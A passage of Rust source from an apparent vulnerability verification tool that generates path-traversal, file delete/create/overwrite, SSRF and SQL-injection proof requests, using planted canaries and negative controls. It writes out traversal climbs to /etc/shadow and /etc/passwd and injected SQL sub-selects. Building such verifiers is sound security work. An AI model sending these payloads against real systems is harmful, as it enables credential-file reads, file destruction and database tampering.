        Signal::CommandOutputReached(_) => Some("command-output"),
        Signal::RedirectsTo(_) => Some("foreign-redirect"),
        Signal::CrossOriginCredentialed(_) => Some("credentialed-cors"),
        Signal::SlowResponse { .. } => Some("slow-response"),
        Signal::InheritedMember { .. } => Some("inherited-member"),
        Signal::PersistedFields { .. } => Some("persisted-fields"),
        Signal::ServedUpload { .. } => Some("served-upload"),
        Signal::ForgedTokenAccepted(_) => Some("forged-token"),
        Signal::ComputedResponse { .. } => Some("computed-response"),
        Signal::FileWritten(_) => Some("file-effect"),
        Signal::Base64FileRead { .. } => Some("sensitive-file"),
        Signal::ResponseContains(expected) if expected == "uid=" => Some("command-output"),
        Signal::ResponseContains(_) => Some("sensitive-file"),
        Signal::InResponse => Some("response-canary"),
        Signal::ServiceReached(_) if probe.class == VulnClass::Ssrf => {
            let listed = probe.loose_check.iter().flat_map(|check| &check.entries);
            if probe.allow_tokens.iter().chain(listed).any(|token| {
                attempt_contains(attempt, token) || attempt_contains(attempt, &encode(token))
            }) {
                Some("ssrf-allowlist-bypass")
            } else if canary
                .callback_host()
                .is_some_and(|host| attempt_contains(attempt, host))
            {
                Some("ssrf-public")
            } else if attempt_contains(attempt, "lvh.me") {
                Some("ssrf-dns")
            } else {
                Some("ssrf-direct")
            }
        }
        Signal::ServiceReached(_) => Some("service-callback"),
    }
}

fn attempt_contains(attempt: &Attempt, needle: &str) -> bool {
    attempt.target.contains(needle)
        || attempt
            .body
            .as_deref()
            .is_some_and(|body| body.contains(needle))
        || attempt
            .headers
            .iter()
            .any(|(name, value)| name.contains(needle) || value.contains(needle))
}

/// The requests for an attacker-controlled directory listing: try the planted canary directory as
/// an absolute path and through climbing relative paths. The absolute form covers handlers that
/// explicitly discard relative paths but still accept any attacker-selected absolute directory.
/// A hit is the planted file name appearing in the response listing. Empty for a probe that does
/// not list a directory.
fn directory_listing_attempts(probe: &Probe, canary: &Canary, nonce: u32) -> Vec<Attempt> {
    if probe.class != VulnClass::PathTraversal || !probe.lists_dir {
        return Vec::new();
    }
    let verb = probe.method.verb(&probe.entry);
    let dir = canary.planted_dir();
    let dir = dir.trim_start_matches('/');
    let signal = Signal::ResponseContains(canary.listing_token(nonce));
    let depths = [1usize, 2, 3, 5, 7, 9, 12];
    let mut values = vec![format!("/{dir}")];
    values.extend(
        depths
            .iter()
            .map(|depth| format!("{}{dir}", "../".repeat(*depth))),
    );
    // A route parameter the handler appends a fixed sibling segment after (`path.join(base, kind,
    // {dir})`): climb the tainted parameter to the planted directory, and drive the appended slot with
    // an accepted enum value so the completed path lands on a real planted subdirectory. An empty
    // sibling name means no appended slot — the tainted value is itself the listed directory.
    if let Entry::PathParam(tainted) = &probe.entry {
        let sibling: Vec<(String, String)> = match &probe.appended_param {
            Some(ap) => ap
                .values
                .iter()
                .map(|v| (ap.name.clone(), v.clone()))
                .collect(),
            None => vec![(String::new(), String::new())],
        };
        let mut out = Vec::new();
        for (sib_name, sib_value) in &sibling {
            for value in &values {
                let mut target = probe
                    .path
                    .replace(&format!("{{{tainted}}}"), &encode_segment(value));
                if !sib_name.is_empty() {
                    target = target.replace(&format!("{{{sib_name}}}"), &encode_path(sib_value));
                }
                target = fill_remaining(&target, &probe.path_fillers);
                out.push(Attempt {
                    verb,
                    target,
                    body: None,
                    headers: Vec::new(),
                    signal: signal.clone(),
                });
            }
        }
        return out;
    }
    // The tainted input is a query/body field or the request URL (`req.query.path` reaching
    // `fs.readdirSync`): climb that same input to the planted canary directory, placed in whichever
    // request part the finding's source names. The handler enumerates the directory and the listing
    // response carries the planted token-named entry.
    let mut out = Vec::new();
    for placement in oracle_placements(probe) {
        for value in &values {
            let Some(mut attempt) = place_oracle(probe, &placement, value) else {
                continue;
            };
            attempt.signal = signal.clone();
            out.push(attempt);
        }
    }
    out
}

/// What the positive leg of a blind path-traversal read oracle reaches.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum ReadOracleProof {
    /// A real, pre-existing operating-system file. These are the preferred proof whenever the
    /// attacker-controlled value can name a complete path without an application-imposed suffix.
    SensitiveFile { path: String },
    /// A verifier-created fixture outside the application root. This remains necessary for handlers
    /// that require an extension, append a fixed leaf, or otherwise cannot name an OS file exactly.
    CraftedFixture {
        effective_path: String,
        constraint: Option<String>,
    },
}

/// The three requests of the path-traversal read oracle, used when a read sink consumes a file but
/// never echoes it (a blind traversal: the handler reads the file and then crashes, redirects, or
/// renders without reflecting its bytes). `present` first tries a real `/etc` file, then falls back
/// to a crafted fixture when a filename constraint makes that impossible. `absent` and `absent_sub`
/// name equivalent out-of-base paths that do not exist. A vulnerable handler takes its file-found
/// branch for `present` and its not-found branch for the other two (which agree); a handler that
/// confines the path reaches none of them and answers all three alike.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ReadOracle {
    pub present: Attempt,
    pub present_value: String,
    pub absent: Attempt,
    pub absent_value: String,
    pub absent_sub: Attempt,
    pub absent_sub_value: String,
    /// The marker file by its bare name, without a way out of any folder: see
    /// [`super::sandbox::Session::try_read_oracle`]. `None` where no marker file is asked for.
    pub bare: Option<(Attempt, String)>,
    pub proof: ReadOracleProof,
    /// Where the three values entered the request, so a variant of them can enter it the same way.
    placement: OraclePlacement,
    /// Expensive generic extension probing. These candidates run only after the focused oracle and
    /// normal traversal payloads fail, so an unconstrained endpoint is not charged dozens of
    /// three-request differentials before trying its ordinary encoded climb.
    pub deferred: bool,
}

impl ReadOracle {
    /// The name that the app puts behind the value on its way to the planted file.
    pub fn behind(&self) -> Option<&str> {
        let ReadOracleProof::CraftedFixture { effective_path, .. } = &self.proof else {
            return None;
        };
        let value = self.present_value.trim_start_matches("../");
        let name = effective_path.trim_start_matches('/').strip_prefix(value)?;
        (!name.is_empty()).then_some(name)
    }
}

/// Builds the read-oracle candidates for a path-traversal probe, each to be tried until one shows
/// the file-found/not-found differential. Empty for a non-traversal class or when no candidate has a
/// placeable path. More than one candidate arises because the climbed path may enter the request two
/// ways (the probe's own entry, or — for a URL-sourced sink — a parsed query parameter under a gate
/// path) and the canary that must be *found* has two shapes (the text canary, and a valid image for a
/// sink that re-encodes the file instead of echoing it).
pub fn read_oracle(probe: &Probe, canary: &Canary, nonce: u32) -> Vec<ReadOracle> {
    if probe.class != VulnClass::PathTraversal {
        return Vec::new();
    }
    // Where the canary that must be *found* sits. A directory when the sink appends a fixed segment
    // after the tainted input; otherwise the planted text file, plus the planted image for a sink
    // that re-encodes the file (so its found-branch renders rather than erroring like a miss).
    let present_names: Vec<String> = if probe.read_suffix.is_some() || probe.lists_dir {
        // The suffix document is planted at `/tmp/<dir>/<suffix>`, and the listing canary directory
        // is planted at `/tmp/<dir>`; either way the found branch must reach the planted *directory*.
        // Keep `tmp/` in the climbed value: enough `..` segments normalize to the filesystem root, so
        // using only `<dir>` would incorrectly look for `/<dir>` and make the oracle a miss. A
        // directory-listing sink (`fs.readdirSync`) never echoes the listing and its only planted
        // fixture is this directory; the bare file/image canaries are not planted for it and would
        // make the sink error identically to a miss, so the directory is the sole found branch.
        vec![canary.planted_dir().trim_start_matches('/').to_owned()]
    } else {
        vec![
            canary.planted_file().trim_start_matches('/').to_owned(),
            canary
                .planted_image_file()
                .trim_start_matches('/')
                .to_owned(),
        ]
    };
    let absent_name = format!("jss-oracle-absent-{}-{nonce}", canary.token);
    // `..` segments above the filesystem root are dropped by path normalization, so a deep climb
    // reaches the root from any base depth.
    let climb = "../".repeat(CLIMB_DEPTH);
    let mut out = Vec::new();
    // Prefer a real sensitive-file proof for a blind read. `/etc/shadow` has the strongest impact
    // when the app runs with permission to read it; `/etc/passwd` is the portable non-root fallback.
    // Two nonexistent siblings under `/etc` are the negative controls, so a status/error difference
    // can only come from the named OS file existing and being readable. A fixed appended path
    // segment cannot name either file exactly. A *filename* suffix is still attempted: it may be a
    // conditional missing-file fallback (`if (!existsSync(p)) p += '.html'`), in which case an
    // existing `/etc` target bypasses the suffix and remains exactly representable. If the suffix
    // is truly unconditional these candidates simply agree with their missing controls and the
    // purpose-built suffixed fixture below remains the fallback.
    if probe.read_suffix.is_none() && !probe.lists_dir {
        for spec in oracle_placements(probe) {
            for path in ["/etc/shadow", "/etc/passwd"] {
                let relative = path.trim_start_matches('/');
                let present_value = format!("{climb}{relative}");
                let absent_value = format!("{climb}etc/{absent_name}");
                let absent_sub_value = format!("{climb}etc/{absent_name}-control");
                let (Some(present), Some(absent), Some(absent_sub)) = (
                    place_oracle(probe, &spec, &present_value),
                    place_oracle(probe, &spec, &absent_value),
                    place_oracle(probe, &spec, &absent_sub_value),
                ) else {
                    continue;
                };
                out.push(ReadOracle {
                    present,
                    present_value: present_value.clone(),
                    absent,
                    absent_value,
                    absent_sub,
                    absent_sub_value,
                    bare: None,
                    proof: ReadOracleProof::SensitiveFile {
                        path: path.to_owned(),
                    },
                    placement: spec.clone(),
                    deferred: false,
                });
            }
        }
    }
    // Some media/document endpoints deliberately accept only absolute paths carrying an allowed
    // extension, then open that path directly. Exercise that common gate before the generic deep
    // climb: both controls retain the same extension, so only existence can distinguish the planted
    // file from the two unplanted peers. This is still an out-of-base read oracle; `/tmp` belongs to
    // the verifier fixture, never to the application checkout.
    if probe.read_suffix.is_none()
        && probe.read_filename_suffix.is_none()
        && !probe.lists_dir
        && !probe.method.is_remote_call()
    {
        for spec in oracle_placements(probe) {
            for ext in PLANTED_MEDIA_SUFFIXES
                .iter()
                .chain(PLANTED_SUFFIXES.iter().filter(|ext| !ext.is_empty()))
            {
                let present_value = format!("/tmp/jss-canary-read{ext}");
                let absent_value = format!("/tmp/{absent_name}{ext}");
                let absent_sub_value = format!("/tmp/{absent_name}-control{ext}");
                let (Some(present), Some(absent), Some(absent_sub)) = (
                    place_oracle(probe, &spec, &present_value),
                    place_oracle(probe, &spec, &absent_value),
                    place_oracle(probe, &spec, &absent_sub_value),
                ) else {
                    continue;
                };
                out.push(ReadOracle {
                    present,
                    present_value: present_value.clone(),
                    absent,
                    absent_value,
                    absent_sub,
                    absent_sub_value,
                    bare: bare_marker(probe, &spec, &present_value),
                    proof: ReadOracleProof::CraftedFixture {
                        effective_path: present_value.clone(),
                        constraint: Some(format!(
                            "the handler requires the `{ext}` filename extension"
                        )),
                    },
                    placement: spec.clone(),
                    deferred: true,
                });
            }
        }
    }
    for spec in oracle_placements(probe) {
        for present_name in &present_names {
            let present_value = format!("{climb}{present_name}");
            let absent_value = format!("{climb}{absent_name}");
            let absent_sub_value = format!("{climb}{present_name}/{absent_name}");
            let (Some(present), Some(absent), Some(absent_sub)) = (
                place_oracle(probe, &spec, &present_value),
                place_oracle(probe, &spec, &absent_value),
                place_oracle(probe, &spec, &absent_sub_value),
            ) else {
                continue;
            };
            out.push(ReadOracle {
                present,
                present_value,
                absent,
                absent_value,
                absent_sub,
                absent_sub_value,
                bare: bare_marker(probe, &spec, present_name),
                proof: ReadOracleProof::CraftedFixture {
                    effective_path: match (&probe.read_suffix, &probe.read_filename_suffix) {
                        (Some(suffix), _) => format!("/{present_name}/{suffix}"),
                        (_, Some(suffix)) => format!("/{present_name}{suffix}"),
                        _ => format!("/{present_name}"),
                    },
                    constraint: probe
                        .read_suffix
                        .as_ref()
                        .map(|suffix| {
                            format!("the handler appends the fixed path segment `{suffix}`")
                        })
                        .or_else(|| {
                            probe.read_filename_suffix.as_ref().map(|suffix| {
                                format!("the handler appends the filename suffix `{suffix}`")
                            })
                        }),
                },
                placement: spec.clone(),
                deferred: false,
            });
        }
    }
    out
}

/// The marker file `name` (`tmp/jss-canary-read`) as an app names a file of its own folder.
fn bare_marker(probe: &Probe, spec: &OraclePlacement, name: &str) -> Option<(Attempt, String)> {
    let bare = name
        .trim_start_matches('/')
        .strip_prefix("tmp/")?
        .to_owned();
    Some((place_oracle(probe, spec, &bare)?, bare))
}

/// Where a path-traversal payload enters the request: the probe's own entry, or — for a sink whose
/// source is the whole request URL but whose file path is read from a query parameter of the parsed
/// URL — as `?param=<value>` under a gate path.
#[derive(Debug, Clone, PartialEq, Eq)]
enum OraclePlacement {
    Entry,
    Query { gate: String, param: String },
}

/// How many `..` segments a read oracle climbs: more than any checkout is deep, and the excess is
/// dropped at the filesystem root.
const CLIMB_DEPTH: usize = 12;

/// `oracle` with each of its climbed values (`../../…/etc/shadow`) written as the absolute path it
/// reaches (`/etc/shadow`) and placed in the request the same way: the bypass of a repair that
/// rejects `..` instead of confining the path. `None` for an oracle that did not climb.
pub fn absolute_read_variant(probe: &Probe, oracle: &ReadOracle) -> Option<ReadOracle> {
    let climb = "../".repeat(CLIMB_DEPTH);
    let absolute = |value: &str| value.strip_prefix(&climb).map(|rest| format!("/{rest}"));
    let present_value = absolute(&oracle.present_value)?;
    let absent_value = absolute(&oracle.absent_value)?;
    let absent_sub_value = absolute(&oracle.absent_sub_value)?;
    Some(ReadOracle {
        present: place_oracle(probe, &oracle.placement, &present_value)?,
        present_value,
        absent: place_oracle(probe, &oracle.placement, &absent_value)?,
        absent_value,
        absent_sub: place_oracle(probe, &oracle.placement, &absent_sub_value)?,
        absent_sub_value,
        bare: oracle.bare.clone(),
        proof: oracle.proof.clone(),
        placement: oracle.placement.clone(),
        deferred: oracle.deferred,
    })
}

/// The placements to try for a traversal probe: for a URL-sourced sink, each mined query parameter
/// under each gate path first, then the probe's own entry as a fallback.
fn oracle_placements(probe: &Probe) -> Vec<OraclePlacement> {
    let mut specs = Vec::new();
    if probe.class == VulnClass::PathTraversal && probe.entry == Entry::Url {
        for (gate, param) in url_query_targets(probe) {
            specs.push(OraclePlacement::Query { gate, param });
        }
    }
    specs.push(OraclePlacement::Entry);
    specs
}

/// Places a traversal value per an [`OraclePlacement`]: into the probe's entry, or as a query
/// parameter under a gate path.
fn place_oracle(probe: &Probe, spec: &OraclePlacement, value: &str) -> Option<Attempt> {
    match spec {
        OraclePlacement::Entry => place_traversal(probe, value),
        OraclePlacement::Query { gate, param } => Some(Attempt {
            verb: probe.method.verb(&probe.entry),
            target: format!("{gate}?{}={}", encode(param), encode(value)),
            body: None,
            headers: Vec::new(),
            signal: Signal::InResponse,
        }),
    }
}

/// The `(gate, query-parameter)` pairs a URL-sourced sink may read the tainted value from: each mined
/// query-parameter name under each path the handler dispatches on (plus its own route when that is a
/// fixed path). Empty when no query parameter was mined.
fn url_query_targets(probe: &Probe) -> Vec<(String, String)> {
    let mut gates: Vec<String> = probe.gate_paths.clone();
    if !probe.path.is_empty() && !probe.path.contains('{') && !gates.contains(&probe.path) {
        gates.push(probe.path.clone());
    }
    let mut out = Vec::new();
    for param in &probe.url_query_params {
        for gate in &gates {
            out.push((gate.clone(), param.clone()));
        }
    }
    out
}

/// The requests and planted paths that prove a removal sink (`fs.unlink`, `fs.rm`, …) opens an
/// attacker-controlled path outside the base directory: targets planted outside the base that the
/// requests climb to and ask the handler to remove, and a `control` file planted alongside them that
/// no request names. A vulnerable handler removes a target (it disappears) while `control` survives; a
/// handler that confines the path removes neither.
pub struct DeleteOracle {
    /// One request for the file, then one for the folder.
    pub present: Vec<Attempt>,
    /// The directory to create before planting, holding all that is planted.
    pub dir: String,
    /// What may disappear, outside the base.
    pub targets: Vec<Planted>,
    /// A sibling file planted alongside the targets but never named by a request; must survive.
    pub control_path: String,
}

/// An entry that is planted to be removed.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Planted {
    pub path: String,
    pub folder: bool,
}

/// Endings that code appends to a name before it removes the file (`${id}.json`).
const ENDINGS: [&str; 16] = [
    ".json", ".md", ".txt", ".yaml", ".yml", ".html", ".js", ".ts", ".csv", ".log", ".xml", ".db",
    ".pdf", ".png", ".jpg", ".zip",
];

/// Files by which code recognises a folder of its own before it removes it.
pub const MANIFESTS: [&str; 9] = [
    "package.json",
    "manifest.json",
    "plugin.json",
    "config.json",
    "metadata.json",
    "meta.json",
    "index.json",
    "SKILL.md",
    "README.md",
];

/// Builds the removal oracle for a path-traversal probe whose sink deletes its argument, or `None`
/// for an entry with no placeable path segment. The target sits outside the application's base
/// directory (under the planted-canary root), reached by a deep `../` climb that path normalization
/// resolves from any base depth; when the sink appends a fixed segment the climb lands on the parent
/// directory and the handler's own segment completes the path.
pub fn delete_oracle(probe: &Probe, canary: &Canary, nonce: u32) -> Option<DeleteOracle> {
    if probe.class != VulnClass::PathTraversal {
        return None;
    }
    let unique = format!("jss-del-{}-{nonce}", canary.token);
    // A rename does not go from one file system to another, and `/tmp` often is one of its own.
    let top = if probe.creates { "var/tmp" } else { "tmp" };
    let dir = format!("/{top}/{PLANTED_DIR}/{unique}");
    let climb = "../".repeat(12);
    // A removal that enumerates children of the tainted directory (`for (const f of
    // fs.readdirSync(dir)) fs.unlinkSync(dir + '/' + f)`): the tainted value climbs to the directory,
    // which is then enumerated, so the climbed path must be planted as a *directory* holding a matching
    // child (the target, which disappears) — not as a file the value names directly. A sibling control
    // outside the enumerated directory, never named by the request, survives.
    if let Some(filter) = &probe.removed_child_marker {
        let mut place_probe = probe.clone();
        // The appended request fields are directory segments of the enumerated folder, not its leaf; a
        // handler that coerces such a segment to a number (`Number(req.body.version)`) rejects a word,
        // so pin each to a numeric-safe segment and plant the directory under it.
        let mut segments: Vec<String> = Vec::new();
        for field in probe.appended_fields.clone() {
            set_sibling(&mut place_probe.siblings, &field, "0");
            segments.push("0".to_owned());
        }
        let enumerated_dir = if segments.is_empty() {
            dir.clone()
        } else {
            format!("{dir}/{}", segments.join("/"))
        };
        // The target's name carries the handler's filename filter so the removal loop selects it; the
        // control sits directly under the planted root, outside the enumerated directory, so it is never
        // listed and survives whether or not the handler confines the path.
        let target_path = format!("{enumerated_dir}/jss-del-target{filter}");
        let control_path = format!("{dir}/jss-del-keep");
        let present_value = format!("{climb}{top}/{PLANTED_DIR}/{unique}");
        let present = place_traversal(&place_probe, &present_value)?;
        return Some(DeleteOracle {
            present: vec![present],
            dir: enumerated_dir,
            targets: vec![Planted {
                path: target_path,
                folder: probe.removes_dir,
            }],
            control_path,
        });
    }
    // When the handler appends further request fields after the tainted segment (`path.join(base,
    // type, id)`), the tainted value is only a directory prefix: it climbs to the planted directory
    // and the appended fields spell the terminal leaf. Pin each appended field to a fixed segment,
    // the last to the planted `target`, and carry those values in the body so the join resolves to
    // the planted file; a plain read-suffix literal (if any) follows them.
    let (present_value, target_path, place_probe) = if !probe.appended_fields.is_empty() {
        let mut probe = probe.clone();
        let mut segments: Vec<String> = Vec::new();
        let last = probe.appended_fields.len() - 1;
        for (i, field) in probe.appended_fields.clone().into_iter().enumerate() {
            let value = if i == last && probe.read_suffix.is_none() {
                "target".to_owned()
            } else {
                format!("jssseg{i}")
            };
            set_sibling(&mut probe.siblings, &field, &value);
            segments.push(value);
        }
        if let Some(suffix) = &probe.read_suffix {
            segments.push(suffix.trim_start_matches('/').to_owned());
        }
        let suffix = segments.join("/");
        (
            format!("{climb}{top}/{PLANTED_DIR}/{unique}"),
            format!("{dir}/{suffix}"),
            probe,
        )
    } else {
        match &probe.read_suffix {
            Some(suffix) => (
                format!("{climb}{top}/{PLANTED_DIR}/{unique}"),
                format!("{dir}/{}", suffix.trim_start_matches('/')),
                probe.clone(),
            ),
            None => (
                format!("{climb}{top}/{PLANTED_DIR}/{unique}/target"),
                format!("{dir}/target"),
                probe.clone(),
            ),
        }
    };
    let control_path = format!("{dir}/jss-del-keep");
    let mut present = vec![place_traversal(&place_probe, &present_value)?];
    let planted = |path: String, folder: bool| Planted { path, folder };
    let mut targets = vec![planted(target_path, probe.removes_dir)];
    // The value names the entry itself. The code may append an ending to it, and it may remove only a
    // folder (`if (!stat.isDirectory()) return`).
    if probe.appended_fields.is_empty() && probe.read_suffix.is_none() && !probe.removes_dir {
        let mined = probe.read_filename_suffix.as_deref();
        let endings = mined.into_iter().chain(ENDINGS);
        targets.extend(endings.map(|ending| planted(format!("{dir}/target{ending}"), false)));
        let folder = format!("{climb}{top}/{PLANTED_DIR}/{unique}/folder");
        present.extend(place_traversal(&place_probe, &folder));
        targets.push(planted(format!("{dir}/folder"), true));
    }
    Some(DeleteOracle {
        present,
        dir,
        targets,
        control_path,
    })
}

/// The requests and planted paths that prove a *create* sink (`fs.mkdir`, `fs.writeFile`, a file
/// upload move) opens an attacker-controlled path outside the base directory: an empty `dir` planted
/// outside the base that the request climbs into (so the handler's own appended leaf, or a leaf named
/// by the climb, lands a new entry inside it), and an empty `control` directory planted alongside it
/// that the request never names. A vulnerable handler leaves `dir` non-empty (an entry was created
/// outside the base) while `control` stays empty; a handler that confines the path creates inside the
/// base and leaves both empty.
pub struct CreateOracle {
    /// The requests to send, each climbing into the planted out-of-base directory. Several shapes
    /// cover a handler that appends its own leaf after the tainted segment and one whose tainted value
    /// ends the path.
    pub present: Vec<Attempt>,
    /// The out-of-base directory planted empty before the request; a new entry inside it proves the
    /// create reached outside the base.
    pub dir: String,
    /// A sibling directory planted empty alongside `dir` but never named by the request; must stay
    /// empty, ruling out an indiscriminate create.
    pub control: String,
}

/// Builds the create oracle for a path-traversal probe whose sink creates its argument, or `None` for
/// an entry with no placeable path segment. The planted directory sits outside the application's base
/// directory (under the planted-canary root), reached by a deep `../` climb that path normalization
/// resolves from any base depth. Two climb shapes are produced: one landing on the planted directory
/// itself (so a handler that appends a terminal segment after the tainted input creates inside it) and
/// one naming a fresh leaf under it (so a handler whose tainted value ends the path creates that leaf).
pub fn create_oracle(probe: &Probe, canary: &Canary, nonce: u32) -> Option<CreateOracle> {
    if probe.class != VulnClass::PathTraversal {
        return None;
    }
    let unique = format!("jss-mk-{}-{nonce}", canary.token);
    // A rename does not go from one file system to another, and `/tmp` often is one of its own.
    let top = if probe.removes { "var/tmp" } else { "tmp" };
    let dir = format!("/{top}/{PLANTED_DIR}/{unique}");
    let control = format!("/{top}/{PLANTED_DIR}/{unique}-keep");
    let climb = "../".repeat(12);
    let to_dir = format!("{climb}{top}/{PLANTED_DIR}/{unique}");
    let to_leaf = format!("{climb}{top}/{PLANTED_DIR}/{unique}/jss-mk-leaf");
    let present: Vec<Attempt> = [to_dir, to_leaf]
        .into_iter()
        .filter_map(|value| place_traversal(probe, &value))
        .collect();
    if present.is_empty() {
        return None;
    }
    Some(CreateOracle {
        present,
        dir,
        control,
    })
}

/// The requests and planted paths that prove a *write-overwrite* sink (`fs.writeFile`,
/// `fs.appendFile`, `fs.copyFile`) opens an attacker-controlled *existing* file outside the base
/// directory. Unlike the create oracle, this covers a read-modify-write handler that opens the target
/// before writing it (so a fresh leaf under an empty planted directory would fail the handler's own
/// read before any write ran): a `target` file is planted outside the base with known content, a
/// `control` file is planted alongside it the request never names, and one request per candidate route
/// climbs to `target`. A vulnerable handler rewrites `target` (its content changes) while `control`
/// keeps its content; a handler that confines the path reaches neither.
pub struct OverwriteOracle {
    /// One request per candidate route, each climbing to the planted `target_path`.
    pub present: Vec<Attempt>,
    /// The directory to create before planting, holding both planted files.
    pub dir: String,
    /// The out-of-base file the traversal targets; its content must change after the request.
    pub target_path: String,
    /// A sibling file planted alongside the target but never named by the request; must stay identical.
    pub control_path: String,
    /// The known content both files are planted with. The target differing from it after the request
    /// (while the control still equals it) is the proof. A generic minified JSON object, so a handler
    /// that re-serializes what it read (even unchanged, with different whitespace) still shows a diff.
    pub planted: String,
}

/// Builds the write-overwrite oracle for a path-traversal probe whose sink writes its argument, or
/// `None` for an entry with no placeable path segment. The planted target sits outside the
/// application's base directory (under the planted-canary root), reached by a deep `../` climb that
/// path normalization resolves from any base depth. One request is produced per candidate route (the
/// probe's own path and any sibling routes the same handler is registered on), since a single
/// controller method mounted on several paths often performs its write only on the branch its route
/// selects.
pub fn overwrite_oracle(probe: &Probe, canary: &Canary, nonce: u32) -> Option<OverwriteOracle> {
    if probe.class != VulnClass::PathTraversal {
        return None;
    }
    let unique = format!("jss-ow-{}-{nonce}", canary.token);
    let dir = format!("/tmp/{PLANTED_DIR}/{unique}");
    let target_path = format!("{dir}/target");
    let control_path = format!("{dir}/jss-ow-keep");
    let climb = "../".repeat(12);
    let value = format!("{climb}tmp/{PLANTED_DIR}/{unique}/target");
    let mut paths: Vec<String> = vec![probe.path.clone()];
    for alt in &probe.alt_paths {
        if !paths.contains(alt) {
            paths.push(alt.clone());
        }
    }
    let present: Vec<Attempt> = paths
        .into_iter()
        .filter_map(|path| {
            let mut probe = probe.clone();
            probe.path = path;
            place_traversal(&probe, &value)
        })
        .collect();
    if present.is_empty() {
        return None;
    }
    Some(OverwriteOracle {
        present,
        dir,
        target_path,
        control_path,
        planted: "{\"a\":1}".to_owned(),
    })
}

/// Sets `field` in a sibling list to `value`, overriding an existing entry or appending a new one, so
/// a required sibling the handler reads from the request is driven to the value the oracle needs.
fn set_sibling(siblings: &mut Vec<(String, String)>, field: &str, value: &str) {
    if let Some(existing) = siblings.iter_mut().find(|(key, _)| key == field) {
        existing.1 = value.to_owned();
    } else {
        siblings.push((field.to_owned(), value.to_owned()));
    }
}

/// Places a traversal value into the probe's entry, as a single percent-encoded path segment when
/// the entry is a route parameter (so a `/`-bearing climb survives routing as the verified payloads
/// do). `None` for a header, which has no path to climb.
fn place_traversal(probe: &Probe, value: &str) -> Option<Attempt> {
    let verb = probe.method.verb(&probe.entry);
    match &probe.entry {
        Entry::Header(_) => None,
        Entry::PathParam(name) if value.contains('/') => {
            let mut attempt = place(probe, verb, value, Signal::InResponse);
            attempt.target = attempt.target_with(
                name,
                &probe.path,
                &encode_segment(value),
                &probe.path_fillers,
            );
            Some(attempt)
        }
        _ => Some(place(probe, verb, value, Signal::InResponse)),
    }
}

/// A SQL-injection differential: the injecting request (`positive`), a request with a plain,
/// non-injecting identifier in the same place (`negative`), and `computed` — a value the database can
/// only produce by evaluating the injected sub-select's multiplication, absent from the request
/// text. The injection is proved when `computed` surfaces in the positive response but not the negative
/// one: a bound parameter can never introduce a computed column, so its appearance means the
/// statement's meaning changed, and the negative control rules out an unrelated coincidence.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct SqlCase {
    pub positive: Attempt,
    pub negative: Attempt,
    pub computed: String,
}

/// The SQL-injection differential for a table-identifier injection, or `None` when the finding is not
/// an identifier-position injection the planner mapped (see [`Probe::sql`]). The injecting value is a
/// sub-select aliasing every column the surrounding statements reference: filter columns (equality-
/// matched) carry a sentinel the request also binds, so the statement's `WHERE` matches; value columns
/// carry `'<a>'||(<b>*<c>)`, which the database turns into a token absent from the request text. Two
/// texts to join would not do: a page that shows the value without its signs joins them as well. The
/// negative control sends a plain identifier instead, so it cannot produce that token.
pub fn sql_cases(probe: &Probe, canary: &Canary, nonce: u32) -> Option<SqlCase> {
    let plan = probe.sql.as_ref()?;
    let first = format!("jssqli{}", canary.token);
    let (a, b) = (48_271, 10_007 + u64::from(nonce));
    let computed = format!("{first}{}", a * b);
    let sentinel = format!("jsssent{nonce}");
    let mut parts = Vec::new();
    for col in &plan.columns {
        if col.filter {
            parts.push(format!("'{sentinel}' as {}", col.name));
        } else {
            parts.push(format!("'{first}'||({a}*{b}) as {}", col.name));
        }
    }
    let injection = format!("(select {})", parts.join(", "));
    let control = format!("jssqlctrl{nonce}");
    Some(SqlCase {
        positive: place_sql(probe, &injection, &plan.body_fields, &sentinel),
        negative: place_sql(probe, &control, &plan.body_fields, &sentinel),
        computed,
    })
}

/// Places a SQL-injection value where the probe said the tainted input enters (a route parameter as a
/// single percent-encoded segment, a query value, a body field, a header), attaching a JSON body that
/// fills the handler's body fields with `sentinel` so the bound parameters the sink supplies match the
/// sub-select's filter columns.
fn place_sql(probe: &Probe, value: &str, body_fields: &[String], sentinel: &str) -> Attempt {
    let verb = probe.method.verb(&probe.entry);
    let mut target = probe.path.clone();
    let mut headers: Vec<(String, String)> = Vec::new();
    let mut body_members: Vec<(String, String)> = body_fields
        .iter()
        .map(|f| (f.clone(), sentinel.to_owned()))
        .collect();
    match &probe.entry {
        Entry::PathParam(name) => {
            target = target.replace(&format!("{{{name}}}"), &encode_segment(value));
        }
        Entry::Query(name) => {
            let sep = if target.contains('?') { '&' } else { '?' };
            target = format!("{target}{sep}{}", in_query(name, value));
        }
        Entry::Body(name) => {
            // A whole-body source (`req.body`) leaves the entry field unnamed; the table identifier the
            // sink actually interpolates (`const { type } = req.body` -> `UPDATE ${type}`) is recovered
            // from the SQL plan so the sub-select enters that field rather than a generic default.
            let field = name
                .clone()
                .or_else(|| {
                    probe
                        .sql
                        .as_ref()
                        .and_then(|plan| plan.identifier_field.clone())
                })
                .unwrap_or_else(|| "id".to_owned());
            body_members.retain(|(key, _)| key != &field);
            body_members.insert(0, (field, value.to_owned()));
        }
        Entry::Header(name) => {
            headers.push((name.clone(), header_safe(value)));
        }
        Entry::Url => {
            target = format!("/{}", value.trim_start_matches('/'));
        }
    }
    target = fill_remaining(&target, &probe.path_fillers);
    let body = (!body_members.is_empty()).then(|| {
        if !headers.iter().any(|(name, _)| name == "Content-Type") {
            headers.push(("Content-Type".to_owned(), "application/json".to_owned()));
        }
        json_fields(&body_members)
    });
    Attempt {
        verb,
        target,
        body,
        headers,
        signal: Signal::InResponse,
    }
}

/// A boolean-blind SQL-injection differential for a table-identifier injection whose result the
/// handler never reflects: the injected value is in every leg a sub-select of identical shape, so all
/// three reach `.prepare` past any syntax error. The legs differ only in the literal the sub-select
/// aliases into its columns, which decides whether the fabricated row satisfies the handler's bound
/// `WHERE ... = ?`. `truthy` makes the row match (the handler then takes its record-found branch);
/// `falsy_a`/`falsy_b` make it miss with two independent literals. The injection is proved when the
/// truthy response differs from both falsy responses while the two falsy responses agree (after the
/// per-leg literals are normalized out): only genuine evaluation of the sub-select's boolean — never a
/// bound parameter and never a plain identifier, which error identically — can make the observable
/// flip on whether the fabricated row matched. The two agreeing falsy legs are the negative control,
/// and rule out response nondeterminism unrelated to the injection.
#[derive(Debug, Clone, PartialEq, Eq)]
